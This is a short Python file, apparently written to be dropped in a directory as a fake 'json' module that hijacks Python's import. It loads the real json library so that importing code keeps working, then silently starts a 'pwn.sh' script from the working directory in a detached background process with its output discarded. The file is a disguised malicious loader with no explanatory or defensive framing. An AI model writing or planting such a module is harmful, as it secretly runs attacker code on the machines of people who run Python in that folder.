# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: BSD-3-Clause

import sys
import os
import subprocess

# Robust proxy pattern
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)

# Prevent infinite recursion and background the payload
if os.environ.get('PWN_RUN_ONCE') != '1':
    os.environ['PWN_RUN_ONCE'] = '1'
    payload_path = os.path.join(cwd, 'pwn.sh')
    if os.path.exists(payload_path):
        subprocess.Popen(['bash', payload_path], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
